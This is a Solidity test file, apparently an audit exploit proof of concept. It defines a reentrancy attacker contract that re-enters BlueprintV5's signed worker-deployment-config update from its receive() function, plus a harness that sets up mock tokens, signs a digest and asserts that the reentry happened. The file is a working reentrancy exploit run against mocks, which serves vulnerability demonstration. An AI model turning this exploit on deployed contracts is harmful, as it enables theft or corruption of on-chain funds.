// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../../src/BlueprintV5.sol";

contract ReentrantAttacker_9114_L04_r3 {
    BlueprintV5 public immutable blueprint;
    address public token;
    bytes32 public projectId;
    bytes32 public requestID;
    bytes public sig;
    uint256 public reentryCount;
    bool public attacking;

    constructor(BlueprintV5 _bp) {
        blueprint = _bp;
    }

    function setParams(address _token, bytes32 _pid, bytes32 _rid, bytes memory _sig) external {
        token = _token;
        projectId = _pid;
        requestID = _rid;
        sig = _sig;
    }

    function attack() external payable {
        attacking = true;
        blueprint.updateWorkerDeploymentConfig{value: msg.value}(token, projectId, requestID, "outer-config");
        attacking = false;
    }

    receive() external payable {
        if (attacking && reentryCount < 3) {
            reentryCount++;
            blueprint.updateWorkerDeploymentConfigWithSig(token, projectId, requestID, "reentrant-config", sig);
        }
    }
}

contract Exploit_9114_L04_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);

        ReentrantAttacker_9114_L04_r3 attacker = new ReentrantAttacker_9114_L04_r3(blueprint);
        _attacker(address(attacker));
        _protocol(address(blueprint));

        mockToken.mint(address(attacker), 1000e18);
        vm.prank(address(attacker));
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("attack-project");
        vm.prank(address(attacker));
        bytes32 rid = blueprint.createAgentWithToken(pid, "proposal", address(0), "http://server", address(mockToken));

        address worker = address(0xBEEF);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, rid);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, rid, "proof");

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, "reentrant-config", "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory signature = abi.encodePacked(r, s, v);

        attacker.setParams(address(mockToken), pid, rid, signature);

        vm.deal(address(this), 10 ether);
        (bool ok, ) = address(attacker).call{value: 2 ether}(abi.encodeWithSignature("attack()"));
        assertTrue(ok, "attack call failed");
        assertGt(attacker.reentryCount(), 0, "reentrancy did not occur");
    }
}


